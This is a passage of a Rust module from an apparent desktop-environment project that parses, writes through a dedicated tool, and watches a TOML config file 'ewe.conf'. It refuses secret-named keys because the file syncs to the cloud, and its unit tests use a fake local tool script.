//! `ewe.conf` — the machine as one file (RFC-001), through the one library
//! that reads and writes it (`ewe-conf`, RFC-016 §6).
//!
//! - **Read** it: [`Conf::load`] parses `$XDG_CONFIG_HOME/ewe/ewe.conf` with
//!   `ewe-conf`'s own reader (TOML, in the file's order), [`Conf::get`] reads a
//!   dotted key into any serde type. Quoted parts keep their dots, as in TOML
//!   and `ewe-conf`: `plugins.settings."ewe.dock".autohide`. A number steps
//!   into an array of tables: `desktop.window_rules.0.class` (reading only).
//! - **Write** it in process: [`set`] (and [`Writer::system`]) call the
//!   `ewe-conf` library — the same validation, the same atomic write under
//!   the same lock, the same apply of the domain and the same auto-sync as
//!   `ewe-conf set`, without starting a process. Use [`set_async`] (or
//!   `ewe::desktop::set_conf`, a `Task`) from a UI: a write may run hooks for
//!   a second. [`Writer::with_tool`] still runs a given `ewe-conf` program
//!   (tests, a tool of another version). A startup command or shortcut
//!   written this way was written on this computer, so it runs here; one that
//!   came from the account stays off until this computer says yes, whatever is
//!   applied in process (`ewe_conf::held`).
//! - **Never a secret** — house rule 2: the file syncs to the cloud. [`set`]
//!   refuses a key or a value field that names one (password, token, secret…);
//!   those belong in the keyring.
//! - **Follow** it: [`watch`] calls back after `ewe-conf` (or anyone) replaced
//!   the file, once per burst, and only when the content changed.
//!
//! What belongs in `ewe.conf` and what in an app's own state: see the crate
//! docs (`ewe-desktop`, "ewe.conf or app state?").
//!
//! A value that was never written is absent here; `ewe-conf get` knows the
//! defaults of the theme keys and a few others — [`query`] asks it.

use std::ffi::OsStr;
use std::io::Read;
use std::path::{Path, PathBuf};
use std::process::{Command, ExitStatus, Stdio};
use std::sync::mpsc;
use std::time::{Duration, Instant};

use serde::Serialize;
use serde::de::DeserializeOwned;

use crate::xdg;

/// The file's name in `$XDG_CONFIG_HOME/ewe/`.
pub const FILE_NAME: &str = "ewe.conf";
/// The one writer.
pub const TOOL: &str = "ewe-conf";
/// A [`Writer::config_home`]'s `XDG_STATE_HOME`, inside it.
const SANDBOX_STATE: &str = ".state";
/// How long a write may take before it is given up (`ewe-conf` applies the
/// domain and may run hooks; it must never hang a caller — house rule 5).
pub const DEFAULT_TIMEOUT: Duration = Duration::from_secs(30);

#[cfg(feature = "watch")]
pub use crate::watch::{SETTLE, Watch};

/// `$XDG_CONFIG_HOME/ewe/ewe.conf` (where `ewe-conf` keeps it).
pub fn path() -> PathBuf {
    ewe_conf::Env::from_process().conf()
}

// ---------------------------------------------------------------------------
// Errors
// ---------------------------------------------------------------------------

/// Why a read or a write did not happen.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum ConfError {
    /// `ewe-conf` was not found (`$EWE_BIN`, the deployed payload, `PATH`, `/usr/bin`).
    NotInstalled,
    /// The dotted key is malformed (an empty part, a stray quote).
    BadKey {
        /// The key as given.
        key: String,
        /// What is wrong with it.
        message: String,
    },
    /// The key or a field of the value names a secret: keyring only (rule 2).
    Secret {
        /// The key as given.
        key: String,
    },
    /// The value cannot go into the file (null, not serializable).
    BadValue {
        /// The key the value was for.
        key: String,
        /// What is wrong with the value.
        message: String,
    },
    /// `ewe-conf` refused, with its JSON reason (`bad-key`, `bad-value`, …).
    Refused {
        /// The reason code (`bad-key`, `no-key` …).
        error: String,
        /// The key `ewe-conf` names, or the one given.
        key: String,
        /// `ewe-conf`'s own words; may be empty.
        message: String,
    },
    /// `ewe-conf` could not be run, timed out or answered something unreadable.
    Failed(String),
    /// The file could not be read or is not TOML.
    Read(String),
}

impl std::fmt::Display for ConfError {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            ConfError::NotInstalled => write!(f, "ewe-conf is not installed"),
            ConfError::BadKey { key, message } => write!(f, "bad key {key}: {message}"),
            ConfError::Secret { key } => {
                write!(f, "{key} names a secret; secrets live in the keyring, never in ewe.conf")
            }
            ConfError::BadValue { key, message } => write!(f, "bad value for {key}: {message}"),
            ConfError::Refused { error, key, message } => write!(f, "ewe-conf refused {key}: {error} {message}"),
            ConfError::Failed(m) => write!(f, "ewe-conf failed: {m}"),
            ConfError::Read(m) => write!(f, "cannot read ewe.conf: {m}"),
        }
    }
}

impl std::error::Error for ConfError {}

// ---------------------------------------------------------------------------
// Keys
// ---------------------------------------------------------------------------

/// Split a dotted key the TOML way, like `ewe-conf`'s `split_key`: a quoted
/// part keeps its dots (`plugins.settings."ewe.dock".autohide`); an empty part
/// or a stray quote is an error.
pub fn split_key(key: &str) -> Result<Vec<String>, ConfError> {
    let bad = || ConfError::BadKey { key: key.to_string(), message: format!("bad key: {key}") };
    let chars: Vec<char> = key.chars().collect();
    let mut parts = Vec::new();
    let mut cur: Option<String> = None;
    let mut i = 0;
    while i < chars.len() {
        let c = chars[i];
        if c == '"' || c == '\'' {
            if cur.is_some() {
                return Err(bad());
            }
            let end = chars[i + 1..].iter().position(|&d| d == c).map(|p| p + i + 1).ok_or_else(bad)?;
            cur = Some(chars[i + 1..end].iter().collect());
            i = end + 1;
            if i < chars.len() && chars[i] != '.' {
                return Err(bad());
            }
            continue;
        }
        if c == '.' {
            match cur.take() {
                Some(p) if !p.is_empty() => parts.push(p),
                _ => return Err(bad()),
            }
        } else {
            cur.get_or_insert_with(String::new).push(c);
        }
        i += 1;
    }
    match cur {
        Some(p) if !p.is_empty() => parts.push(p),
        _ => return Err(bad()),
    }
    Ok(parts)
}

const SECRET_WORDS: &[&str] =
    &["password", "passwd", "passphrase", "secret", "token", "apikey", "api_key", "private_key", "credential"];

/// Whole words only (`_`, `-`, `.` separated): `password`, `api_key`, `auth-token`
/// are secrets; `max_tokens` and `secretary` are not.
fn is_secret_name(name: &str) -> bool {
    let lower = name.to_ascii_lowercase();
    let words: Vec<&str> = lower.split(['_', '-', '.']).filter(|w| !w.is_empty()).collect();
    SECRET_WORDS.iter().any(|w| {
        if w.contains('_') {
            lower.contains(w) && !lower.contains(&format!("{w}s"))
        } else {
            words.iter().any(|x| x == w)
        }
    })
}

fn value_names_secret(v: &serde_json::Value) -> bool {
    match v {
        serde_json::Value::Object(m) => m.iter().any(|(k, v)| is_secret_name(k) || value_names_secret(v)),
        serde_json::Value::Array(a) => a.iter().any(value_names_secret),
        _ => false,
    }
}

fn has_null(v: &serde_json::Value) -> bool {
    match v {
        serde_json::Value::Null => true,
        serde_json::Value::Object(m) => m.values().any(has_null),
        serde_json::Value::Array(a) => a.iter().any(has_null),
        _ => false,
    }
}

/// The checks every write passes before `ewe-conf` is even started.
fn check(key: &str, value: Option<&serde_json::Value>) -> Result<(), ConfError> {
    let parts = split_key(key)?;
    if parts.iter().any(|p| is_secret_name(p)) || value.is_some_and(value_names_secret) {
        return Err(ConfError::Secret { key: key.to_string() });
    }
    if value.is_some_and(has_null) {
        return Err(ConfError::BadValue {
            key: key.to_string(),
            message: "null has no place in ewe.conf (unset the key instead)".into(),
        });
    }
    Ok(())
}

// ---------------------------------------------------------------------------
// Reading
// ---------------------------------------------------------------------------

/// A parsed `ewe.conf`. Cheap to clone; compare two to see whether anything changed.
#[derive(Debug, Clone, Default, PartialEq)]
pub struct Conf {
    root: toml::Table,
}

impl Conf {
    /// Parse TOML text, with `ewe-conf`'s reader (the file's key order).
    pub fn parse(text: &str) -> Result<Conf, ConfError> {
        let doc = ewe_conf::doc::parse(text).map_err(|e| ConfError::Read(e.0))?;
        ewe_conf::value::table_to_toml(&doc)
            .map(|root| Conf { root })
            .ok_or_else(|| ConfError::Read("a value TOML cannot hold".into()))
    }

    /// Read a file. A missing file is an empty conf (a fresh machine).
    pub fn read(path: &Path) -> Result<Conf, ConfError> {
        match std::fs::read_to_string(path) {
            Ok(text) => Conf::parse(&text),
            Err(e) if e.kind() == std::io::ErrorKind::NotFound => Ok(Conf::default()),
            Err(e) => Err(ConfError::Read(e.to_string())),
        }
    }

    /// This user's `ewe.conf`; empty when it is missing or unreadable.
    pub fn load() -> Conf {
        Conf::read(&path()).unwrap_or_default()
    }

    /// The whole document.
    pub fn table(&self) -> &toml::Table {
        &self.root
    }

    /// `true` when the file has no keys (or was missing).
    pub fn is_empty(&self) -> bool {
        self.root.is_empty()
    }

    /// The raw value at a dotted key.
    pub fn value(&self, key: &str) -> Option<&toml::Value> {
        let parts = split_key(key).ok()?;
        let (first, rest) = parts.split_first()?;
        let mut node = self.root.get(first)?;
        for p in rest {
            node = match node {
                toml::Value::Table(t) => t.get(p)?,
                toml::Value::Array(a) => a.get(p.parse::<usize>().ok()?)?,
                _ => return None,
            };
        }
        Some(node)
    }

    /// The value at a dotted key as `T`; `None` when absent or of another shape.
    ///
    /// ```
    /// # use ewe_desktop::conf::Conf;
    /// let conf = Conf::parse("[desktop.theme]\naccent = \"#0a84ff\"\n").unwrap();
    /// assert_eq!(conf.get::<String>("desktop.theme.accent").as_deref(), Some("#0a84ff"));
    /// ```
    pub fn get<T: DeserializeOwned>(&self, key: &str) -> Option<T> {
        self.value(key)?.clone().try_into().ok()
    }

    /// [`Conf::get`], or `default`.
    pub fn get_or<T: DeserializeOwned>(&self, key: &str, default: T) -> T {
        self.get(key).unwrap_or(default)
    }

    /// The value at a dotted key as JSON (the shape `ewe-conf dump` prints).
    pub fn json(&self, key: &str) -> Option<serde_json::Value> {
        serde_json::to_value(self.value(key)?).ok()
    }

    /// The whole document as JSON.
    pub fn to_json(&self) -> serde_json::Value {
        serde_json::to_value(&self.root).unwrap_or_default()
    }
}

/// One read of one key from this user's file.
pub fn get<T: DeserializeOwned>(key: &str) -> Option<T> {
    Conf::load().get(key)
}

// ---------------------------------------------------------------------------
// Writing — through ewe-conf only
// ---------------------------------------------------------------------------

/// Where `ewe-conf` (or another of ewe's tools) is: `$EWE_BIN/<name>`, the
/// deployed payload's `bin/` (the dotfile farm, `~/.config/quickshell/../../bin`
/// — what Settings runs), then `PATH`, then `/usr/bin`.
pub fn find_tool(name: &str) -> Option<PathBuf> {
    find_tool_in(name, std::env::var_os("EWE_BIN").as_deref(), &xdg::home(), std::env::var_os("PATH").as_deref())
}

/// [`find_tool`] with the environment spelled out (tests, sandboxes).
pub fn find_tool_in(name: &str, ewe_bin: Option<&OsStr>, home: &Path, path: Option<&OsStr>) -> Option<PathBuf> {
    if name.is_empty() || name.contains('/') {
        return None;
    }
    let mut candidates = Vec::new();
    if let Some(dir) = ewe_bin.filter(|d| !d.is_empty()) {
        candidates.push(PathBuf::from(dir).join(name));
    }
    candidates.push(home.join(".config/quickshell/../../bin").join(name));
    if let Some(p) = path {
        candidates.extend(std::env::split_paths(p).filter(|d| d.is_absolute()).map(|d| d.join(name)));
    }
    candidates.push(Path::new("/usr/bin").join(name));
    candidates.into_iter().find(|c| is_executable(c))
}

fn is_executable(p: &Path) -> bool {
    use std::os::unix::fs::PermissionsExt;
    std::fs::metadata(p).is_ok_and(|m| m.is_file() && m.permissions().mode() & 0o111 != 0)
}

/// Writes `ewe.conf`. [`Writer::system`] writes in process through the
/// `ewe-conf` library (the installed `ewe-conf` program, when there is one,
/// is still what a write's auto-sync runs and where its sibling tools are
/// found); [`Writer::with_tool`] runs a given `ewe-conf` program instead —
/// tests point it at a fake one and [`Writer::config_home`] at a temp dir
/// (the child gets it as `XDG_CONFIG_HOME`, so even the real tool could only
/// write there).
#[derive(Debug, Clone)]
pub struct Writer {
    tool: PathBuf,
    in_process: bool,
    config_home: Option<PathBuf>,
    hooks: bool,
    timeout: Duration,
}

impl Writer {
    /// Writes in process, through the `ewe-conf` library.
    pub fn system() -> Result<Writer, ConfError> {
        let tool = find_tool(TOOL);
        Ok(Writer { in_process: true, ..Writer::with_tool(tool.unwrap_or_else(|| PathBuf::from(TOOL))) })
    }

    /// A given `ewe-conf` executable, run for every call.
    pub fn with_tool(tool: impl Into<PathBuf>) -> Writer {
        Writer { tool: tool.into(), in_process: false, config_home: None, hooks: true, timeout: DEFAULT_TIMEOUT }
    }

    /// Write under this `XDG_CONFIG_HOME`, with the state kept inside it too:
    /// what this computer said yes to (`ewe_conf::held`) must not be answered
    /// by, or for, a file that is not this computer's.
    pub fn config_home(mut self, dir: impl Into<PathBuf>) -> Writer {
        self.config_home = Some(dir.into());
        self
    }

    /// `false` passes `--no-hooks`: no colorscheme run, no shell poke, no
    /// `hyprctl reload` — for a caller that applies the change live itself (the
    /// shell does). Default `true`.
    pub fn hooks(mut self, on: bool) -> Writer {
        self.hooks = on;
        self
    }

    /// How long a call may take (default [`DEFAULT_TIMEOUT`]).
    pub fn timeout(mut self, timeout: Duration) -> Writer {
        self.timeout = timeout;
        self
    }

    /// The `ewe-conf` program: the one this writer runs, or (in process) the
    /// installed one a write's auto-sync runs (`ewe-conf` when none is found).
    pub fn tool(&self) -> &Path {
        &self.tool
    }

    /// Where the in-process writer works: this process's environment, the
    /// writer's `XDG_CONFIG_HOME`, the installed tool.
    fn env(&self) -> ewe_conf::Env {
        let tool = self.tool.is_absolute().then(|| self.tool.clone());
        let env = ewe_conf::Env::from_process().with_tool(tool);
        match &self.config_home {
            Some(dir) => env.with_config_home(dir).with_state_home(dir.join(SANDBOX_STATE)),
            None => env,
        }
    }

    /// `ewe-conf set <key> <value>`: validated, written, applied, synced.
    pub fn set<V: Serialize + ?Sized>(&self, key: &str, value: &V) -> Result<(), ConfError> {
        let json = serde_json::to_value(value)
            .map_err(|e| ConfError::BadValue { key: key.to_string(), message: e.to_string() })?;
        check(key, Some(&json))?;
        if self.in_process {
            return ewe_conf::set(&self.env(), key, ewe_conf::Value::from(&json), self.hooks).map_err(from_lib);
        }
        let out = self.run(&["set", key, &json.to_string()], false)?;
        if out.status.success() { Ok(()) } else { Err(refusal(key, &out)) }
    }

    /// `ewe-conf unset <key>`.
    pub fn unset(&self, key: &str) -> Result<(), ConfError> {
        check(key, None)?;
        if self.in_process {
            return ewe_conf::unset(&self.env(), key, self.hooks).map(drop).map_err(from_lib);
        }
        let out = self.run(&["unset", key], false)?;
        if out.status.success() { Ok(()) } else { Err(refusal(key, &out)) }
    }

    /// `ewe-conf get <key>`: the stored value, or the default `ewe-conf` knows
    /// for a key never written; `None` when there is neither. (Through a
    /// program, a string that reads as JSON — `"true"` — comes back as that
    /// JSON: the tool prints strings bare. In process it is the string.)
    pub fn query(&self, key: &str) -> Result<Option<serde_json::Value>, ConfError> {
        split_key(key)?;
        if self.in_process {
            return ewe_conf::get(&self.env(), key).map(|v| v.map(|v| v.to_serde())).map_err(from_lib);
        }
        let out = self.run(&["get", key], true)?;
        if out.status.success() {
            let text = out.stdout.strip_suffix('\n').unwrap_or(&out.stdout);
            return Ok(Some(
                serde_json::from_str(text).unwrap_or_else(|_| serde_json::Value::String(text.to_string())),
            ));
        }
        match refusal(key, &out) {
            ConfError::Refused { error, .. } if error == "no-key" || error == "no-manifest" => Ok(None),
            other => Err(other),
        }
    }

    /// [`Writer::set`] on a worker thread, awaitable from any executor.
    pub fn set_async(
        &self,
        key: impl Into<String>,
        value: serde_json::Value,
    ) -> crate::blocking::Unblock<Result<(), ConfError>> {
        let w = self.clone();
        let key = key.into();
        crate::unblock(move || w.set(&key, &value))
    }

    /// [`Writer::unset`] on a worker thread.
    pub fn unset_async(&self, key: impl Into<String>) -> crate::blocking::Unblock<Result<(), ConfError>> {
        let w = self.clone();
        let key = key.into();
        crate::unblock(move || w.unset(&key))
    }

    /// [`Writer::query`] on a worker thread.
    pub fn query_async(
        &self,
        key: impl Into<String>,
    ) -> crate::blocking::Unblock<Result<Option<serde_json::Value>, ConfError>> {
        let w = self.clone();
        let key = key.into();
        crate::unblock(move || w.query(&key))
    }

    fn run(&self, args: &[&str], want_stdout: bool) -> Result<Output, ConfError> {
        let mut cmd = Command::new(&self.tool);
        if !self.hooks {
            cmd.arg("--no-hooks");
        }
        cmd.args(args)
            .stdin(Stdio::null())
            .stdout(if want_stdout { Stdio::piped() } else { Stdio::null() })
            .stderr(Stdio::piped());
        if let Some(dir) = &self.config_home {
            cmd.env("XDG_CONFIG_HOME", dir).env("XDG_STATE_HOME", dir.join(SANDBOX_STATE));
        }
        run_with_timeout(&mut cmd, self.timeout).map_err(ConfError::Failed)
    }
}

/// The library's refusal, as the program's would read.
fn from_lib(e: ewe_conf::Error) -> ConfError {
    match e {
        ewe_conf::Error::BadKey { key, message } => ConfError::BadKey { key, message },
        ewe_conf::Error::BadValue { key, message } => ConfError::Refused { error: "bad-value".into(), key, message },
        ewe_conf::Error::Failed(m) => ConfError::Failed(m),
    }
}

/// `ewe-conf`'s reason, from the JSON line it prints on stderr.
fn refusal(key: &str, out: &Output) -> ConfError {
    for line in out.stderr.lines().rev() {
        if let Ok(v) = serde_json::from_str::<serde_json::Value>(line.trim())
            && let Some(error) = v.get("error").and_then(|e| e.as_str())
        {
            let s = |k: &str| v.get(k).and_then(|x| x.as_str()).unwrap_or("").to_string();
            let reported = s("key");
            return ConfError::Refused {
                error: error.to_string(),
                key: if reported.is_empty() { key.to_string() } else { reported },
                message: s("message"),
            };
        }
    }
    let tail: String = out.stderr.chars().rev().take(300).collect::<Vec<_>>().into_iter().rev().collect();
    ConfError::Failed(format!("exit {}: {}", out.status, tail.trim()))
}

/// Write `ewe.conf` in process (hooks on). Blocks: from a UI use [`set_async`].
pub fn set<V: Serialize + ?Sized>(key: &str, value: &V) -> Result<(), ConfError> {
    Writer::system()?.set(key, value)
}

/// Remove a key (in process).
pub fn unset(key: &str) -> Result<(), ConfError> {
    Writer::system()?.unset(key)
}

/// `ewe-conf get` (defaults included), in process.
pub fn query(key: &str) -> Result<Option<serde_json::Value>, ConfError> {
    Writer::system()?.query(key)
}

/// [`set`] off the caller's thread.
pub fn set_async(key: impl Into<String>, value: serde_json::Value) -> crate::blocking::Unblock<Result<(), ConfError>> {
    let key = key.into();
    crate::unblock(move || set(&key, &value))
}

/// [`unset`] off the caller's thread.
pub fn unset_async(key: impl Into<String>) -> crate::blocking::Unblock<Result<(), ConfError>> {
    let key = key.into();
    crate::unblock(move || unset(&key))
}

// ---------------------------------------------------------------------------
// A child with a deadline
// ---------------------------------------------------------------------------

pub(crate) struct Output {
    pub status: ExitStatus,
    pub stdout: String,
    pub stderr: String,
}

/// How long a pipe may stay open after the child exited (a hook it started in
/// the background can inherit it; we do not wait for that one).
const PIPE_GRACE: Duration = Duration::from_millis(300);

fn spawn_retrying(cmd: &mut Command) -> std::io::Result<std::process::Child> {
    // ETXTBSY: a script written a moment ago can still be open for writing in a
    // forked sibling (tests write fake tools); it clears in milliseconds
    let mut tries = 0;
    loop {
        match cmd.spawn() {
            Err(e) if e.raw_os_error() == Some(26) && tries < 10 => {
                tries += 1;
                std::thread::sleep(Duration::from_millis(20));
            }
            other => return other,
        }
    }
}

fn reader<R: Read + Send + 'static>(pipe: Option<R>) -> mpsc::Receiver<String> {
    let (tx, rx) = mpsc::channel();
    match pipe {
        Some(mut p) => {
            std::thread::spawn(move || {
                let mut buf = Vec::new();
                let _ = p.read_to_end(&mut buf);
                let _ = tx.send(String::from_utf8_lossy(&buf).into_owned());
            });
        }
        None => {
            let _ = tx.send(String::new());
        }
    }
    rx
}

pub(crate) fn run_with_timeout(cmd: &mut Command, timeout: Duration) -> Result<Output, String> {
    let mut child = spawn_retrying(cmd).map_err(|e| format!("cannot run {:?}: {e}", cmd.get_program()))?;
    let out_rx = reader(child.stdout.take());
    let err_rx = reader(child.stderr.take());
    let deadline = Instant::now() + timeout;
    let mut nap = Duration::from_millis(5);
    let status = loop {
        match child.try_wait() {
            Ok(Some(status)) => break status,
            Ok(None) if Instant::now() >= deadline => {
                let _ = child.kill();
                let _ = child.wait();
                return Err(format!("{:?} did not answer within {} s", cmd.get_program(), timeout.as_secs()));
            }
            Ok(None) => {
                std::thread::sleep(nap);
                nap = (nap * 2).min(Duration::from_millis(50));
            }
            Err(e) => return Err(e.to_string()),
        }
    };
    let stdout = out_rx.recv_timeout(PIPE_GRACE).unwrap_or_default();
    let stderr = err_rx.recv_timeout(PIPE_GRACE).unwrap_or_default();
    Ok(Output { status, stdout, stderr })
}

// ---------------------------------------------------------------------------
// Watching
// ---------------------------------------------------------------------------

/// Call `on_change` with the new contents after this user's `ewe.conf`
/// changed. `None` when `~/.config/ewe` does not exist or cannot be watched.
#[cfg(feature = "watch")]
pub fn watch<F>(on_change: F) -> Option<Watch>
where
    F: FnMut(Conf) + Send + 'static,
{
    watch_path(path(), on_change)
}

/// [`watch`] for any file. Bursts are coalesced ([`SETTLE`]); a rewrite that
/// changed nothing (`ewe-conf` writing the same value) and a file that does not
/// parse (caught mid-edit by hand) are not reported.
#[cfg(feature = "watch")]
pub fn watch_path<F>(path: PathBuf, mut on_change: F) -> Option<Watch>
where
    F: FnMut(Conf) + Send + 'static,
{
    let mut last = Conf::read(&path).ok();
    let file = path.clone();
    crate::watch::watch_file(path, SETTLE, move || {
        let Ok(now) = Conf::read(&file) else { return };
        if last.as_ref() == Some(&now) {
            return;
        }
        last = Some(now.clone());
        on_change(now);
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    const SAMPLE: &str = r##"
schema = 1

[desktop.theme]
accent = "#0a84ff"
bar_opacity = 90
app_blur = false

[desktop.bar.show]
"plugin:ewe.dock" = true

[[desktop.window_rules]]
class = "steam"
workspace = 4

[[desktop.window_rules]]
class = "kitty"
float = true

[plugins]
enabled = ["ewe.clipboard", "ewe.screenshot"]

[plugins.settings."ewe.dock"]
autohide = true
icon_size = "small"

[desktop.language]
spellcheck = ["en_US", "ka_GE"]
"##;

    #[test]
    fn keys_split_like_ewe_conf() {
        assert_eq!(split_key("desktop.theme.accent").unwrap(), vec!["desktop", "theme", "accent"]);
        assert_eq!(
            split_key("plugins.settings.\"ewe.passwords\".provider").unwrap(),
            vec!["plugins", "settings", "ewe.passwords", "provider"]
        );
        assert_eq!(split_key("a.'b.c'").unwrap(), vec!["a", "b.c"]);
        for bad in ["", ".", "a.", ".a", "a..b", "a.\"b", "a.\"b\"c", "a\"b\"", "a.\"\""] {
            assert!(matches!(split_key(bad), Err(ConfError::BadKey { .. })), "{bad:?} should be refused");
        }
    }

    #[test]
    fn dotted_reads() {
        let c = Conf::parse(SAMPLE).unwrap();
        assert_eq!(c.get::<String>("desktop.theme.accent").as_deref(), Some("#0a84ff"));
        assert_eq!(c.get::<u32>("desktop.theme.bar_opacity"), Some(90));
        assert_eq!(c.get::<bool>("desktop.theme.app_blur"), Some(false));
        assert_eq!(c.get::<bool>("desktop.bar.show.\"plugin:ewe.dock\""), Some(true));
        assert_eq!(c.get::<bool>("plugins.settings.\"ewe.dock\".autohide"), Some(true));
        assert_eq!(c.get::<Vec<String>>("desktop.language.spellcheck").unwrap(), vec!["en_US", "ka_GE"]);
        // a wrong type or a missing key is None, never a panic
        assert_eq!(c.get::<u32>("desktop.theme.accent"), None);
        assert_eq!(c.get::<String>("desktop.theme.nope"), None);
        assert_eq!(c.get::<String>("desktop.theme.accent.deeper"), None);
        assert_eq!(c.get_or("desktop.theme.corner", "medium".to_string()), "medium");
        assert_eq!(c.get::<String>("bad..key"), None);
    }

    #[test]
    fn arrays_of_tables() {
        #[derive(serde::Deserialize, Debug, PartialEq)]
        struct Rule {
            class: String,
            workspace: Option<u32>,
            #[serde(default)]
            float: bool,
        }
        let c = Conf::parse(SAMPLE).unwrap();
        let rules: Vec<Rule> = c.get("desktop.window_rules").unwrap();
        assert_eq!(rules.len(), 2);
        assert_eq!(rules[0], Rule { class: "steam".into(), workspace: Some(4), float: false });
        assert!(rules[1].float);
        assert_eq!(c.get::<String>("desktop.window_rules.1.class").as_deref(), Some("kitty"));
        assert_eq!(c.get::<String>("desktop.window_rules.2.class"), None);
        assert_eq!(c.get::<String>("desktop.window_rules.x.class"), None);
        let json = c.json("desktop.window_rules").unwrap();
        assert_eq!(json[0]["workspace"], 4);
    }

    #[test]
    fn missing_and_broken_files() {
        let dir = tempfile::tempdir().unwrap();
        assert!(Conf::read(&dir.path().join("none.conf")).unwrap().is_empty());
        let broken = dir.path().join("broken.conf");
        std::fs::write(&broken, "[desktop\naccent = ").unwrap();
        assert!(matches!(Conf::read(&broken), Err(ConfError::Read(_))));
    }

    #[test]
    fn secrets_and_nulls_never_leave() {
        assert!(matches!(check("accounts.mail.password", Some(&"x".into())), Err(ConfError::Secret { .. })));
        assert!(matches!(check("sync.api_token", Some(&"x".into())), Err(ConfError::Secret { .. })));
        let mail = serde_json::json!([{"email": "me@example.org", "Password": "hunter2"}]);
        assert!(matches!(check("accounts.mail", Some(&mail)), Err(ConfError::Secret { .. })));
        let ok = serde_json::json!([{"email": "me@example.org", "host": "imap.example.org"}]);
        assert!(check("accounts.mail", Some(&ok)).is_ok());
        assert!(check("safe.ssh_agent", Some(&true.into())).is_ok());
        // whole words only: these are not secrets
        assert!(check("shaun.max_tokens", Some(&4096.into())).is_ok());
        assert!(check("theme.tokens_version", Some(&3.into())).is_ok());
        assert!(check("contacts.secretary", Some(&"x".into())).is_ok());
        assert!(matches!(check("sync.auth-token", Some(&"x".into())), Err(ConfError::Secret { .. })));
        assert!(matches!(check("sync.apiKey", Some(&"x".into())), Err(ConfError::Secret { .. })));
        assert!(matches!(check("a.b", Some(&serde_json::json!({"x": null}))), Err(ConfError::BadValue { .. })));
        assert!(check("a.b", None).is_ok());
    }

    #[test]
    fn tools_are_found_in_order() {
        use std::os::unix::fs::PermissionsExt;
        let dir = tempfile::tempdir().unwrap();
        let home = dir.path().join("home");
        let path_dir = dir.path().join("path");
        let ewe_bin = dir.path().join("ewebin");
        for d in [&home, &path_dir, &ewe_bin] {
            std::fs::create_dir_all(d).unwrap();
        }
        let make = |d: &Path, exec: bool| {
            let f = d.join("ewe-fake-tool");
            std::fs::write(&f, "#!/bin/sh\n").unwrap();
            std::fs::set_permissions(&f, std::fs::Permissions::from_mode(if exec { 0o755 } else { 0o644 })).unwrap();
            f
        };
        let none = find_tool_in("ewe-fake-tool", None, &home, Some(path_dir.as_os_str()));
        assert_eq!(none, None);
        make(&path_dir, false);
        assert_eq!(find_tool_in("ewe-fake-tool", None, &home, Some(path_dir.as_os_str())), None, "not executable");
        let on_path = make(&path_dir, true);
        assert_eq!(find_tool_in("ewe-fake-tool", None, &home, Some(path_dir.as_os_str())), Some(on_path));
        let pinned = make(&ewe_bin, true);
        assert_eq!(
            find_tool_in("ewe-fake-tool", Some(ewe_bin.as_os_str()), &home, Some(path_dir.as_os_str())),
            Some(pinned)
        );
        assert_eq!(find_tool_in("../x", None, &home, None), None);
    }

    /// A fake `ewe-conf` on a temp PATH: it records its argv and environment,
    /// refuses one key the way the real one does, answers `get`.
    fn fake_tool(dir: &Path) -> PathBuf {
        use std::os::unix::fs::PermissionsExt;
        let bin = dir.join("bin");
        std::fs::create_dir_all(&bin).unwrap();
        let tool = bin.join("ewe-conf");
        let log = dir.join("calls.log");
        let script = format!(
            r#"#!/bin/sh
printf '%s|' "$@" >> '{log}'
printf 'XDG=%s\n' "$XDG_CONFIG_HOME" >> '{log}'
echo "some hook noise" >&2
case "$1 $2" in
  "set desktop.theme.corner") echo '{{"error": "bad-value", "key": "desktop.theme.corner", "message": "corner: none|small|medium|large|round"}}' >&2; exit 1 ;;
  "set desktop.boom") echo 'Traceback: boom' >&2; exit 2 ;;
  "get desktop.theme.accent") echo '#0a84ff'; exit 0 ;;
  "get desktop.language.check_spelling") echo 'true'; exit 0 ;;
  "get desktop.window_rules") echo '[{{"class": "steam"}}]'; exit 0 ;;
  "get "*) echo '{{"error": "no-key", "key": "x"}}' >&2; exit 1 ;;
  "--no-hooks set") exit 0 ;;
esac
exit 0
"#,
            log = log.display()
        );
        std::fs::write(&tool, script).unwrap();
        std::fs::set_permissions(&tool, std::fs::Permissions::from_mode(0o755)).unwrap();
        tool
    }

    #[test]
    fn writes_go_through_ewe_conf_as_json() {
        let dir = tempfile::tempdir().unwrap();
        let tool = fake_tool(dir.path());
        let cfg = dir.path().join("config");
        // the PATH lookup finds the fake, the child gets the temp config home
        let bin = tool.parent().unwrap();
        let found = find_tool_in("ewe-conf", None, &dir.path().join("nohome"), Some(bin.as_os_str())).unwrap();
        assert_eq!(found, tool);
        let w = Writer::with_tool(found).config_home(&cfg);

        w.set("desktop.theme.accent", "#ff6b00").unwrap();
        w.set("desktop.theme.app_blur", &true).unwrap();
        w.set("desktop.theme.theme_name", "true").unwrap();
        w.set("plugins.settings.\"ewe.dock\"", &serde_json::json!({"autohide": true})).unwrap();
        w.clone().hooks(false).set("desktop.theme.bar_opacity", &80).unwrap();
        w.unset("desktop.theme.accent").unwrap();

        let log = std::fs::read_to_string(dir.path().join("calls.log")).unwrap();
        let lines: Vec<&str> = log.lines().collect();
        let xdg = format!("XDG={}", cfg.display());
        assert_eq!(lines[0], format!("set|desktop.theme.accent|\"#ff6b00\"|{xdg}"));
        assert_eq!(lines[1], format!("set|desktop.theme.app_blur|true|{xdg}"));
        // a string that looks like JSON stays a string
        assert_eq!(lines[2], format!("set|desktop.theme.theme_name|\"true\"|{xdg}"));
        assert_eq!(lines[3], format!("set|plugins.settings.\"ewe.dock\"|{{\"autohide\":true}}|{xdg}"));
        assert_eq!(lines[4], format!("--no-hooks|set|desktop.theme.bar_opacity|80|{xdg}"));
        assert_eq!(lines[5], format!("unset|desktop.theme.accent|{xdg}"));
    }

    #[test]
    fn refusals_are_parsed() {
        let dir = tempfile::tempdir().unwrap();
        let w = Writer::with_tool(fake_tool(dir.path())).config_home(dir.path().join("config"));
        match w.set("desktop.theme.corner", "huge") {
            Err(ConfError::Refused { error, key, message }) => {
                assert_eq!(error, "bad-value");
                assert_eq!(key, "desktop.theme.corner");
                assert!(message.starts_with("corner:"));
            }
            other => panic!("{other:?}"),
        }
        assert!(matches!(w.set("desktop.boom", &1), Err(ConfError::Failed(m)) if m.contains("boom")));
        // refused before the tool runs
        assert!(matches!(w.set("sync.password", "x"), Err(ConfError::Secret { .. })));
